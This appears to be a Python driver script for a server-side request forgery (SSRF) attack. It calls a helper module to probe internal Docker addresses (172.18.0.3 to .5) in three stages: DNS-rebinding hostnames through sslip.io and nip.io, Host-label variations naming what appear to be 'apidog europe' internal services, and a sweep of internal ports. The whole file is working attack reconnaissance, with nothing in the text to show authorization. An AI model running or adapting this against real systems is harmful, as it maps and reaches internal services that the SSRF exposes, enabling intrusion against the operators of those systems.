import sys,json
sys.path.insert(0,'/root/i85414')
import ssrf_eu as S
stage=sys.argv[1]
if stage=="dns":
    t={
      "d_ssl_3":"http://172.18.0.3.sslip.io/",
      "d_ssl_4":"http://172.18.0.4.sslip.io/",
      "d_ssl_5":"http://172.18.0.5.sslip.io/",
      "d_nip":"http://172.18.0.3.nip.io/",
      "d_ctrl":"http://foo.172.18.0.3.sslip.io/",
    }
    out=S.run(t,3)
elif stage=="hosts":
    # vary Host via sslip subdomain labels; also test 443/5634/5636 on .3/.4/.5
    t={}; i=0
    for ip in ["172.18.0.3","172.18.0.4","172.18.0.5"]:
        for h in ["apidog_europe_main","apidog_europe_ws_entry","apidog_europe_docs","apidog_europe_waf","localhost","apidog-europe-main","main","docs"]:
            i+=1; t["h%02d"%i]="http://%s.%s.sslip.io/"%(h,ip)
    out=S.run(t,4)
elif stage=="ports":
    t={}; i=0
    for ip in ["172.18.0.3","172.18.0.4","172.18.0.5"]:
        for port in [443,5634,5636,9000,9001,2379,8081,8443,5000,4000,7000]:
            i+=1; t["p%03d"%i]="http://%s:%d/"%(ip,port)
    out=S.run(t,4)
json.dump(out,open("/root/i85414/ssrf_s2_%s.json"%stage,"w"),indent=1)
print("SAVED",stage,len(out))
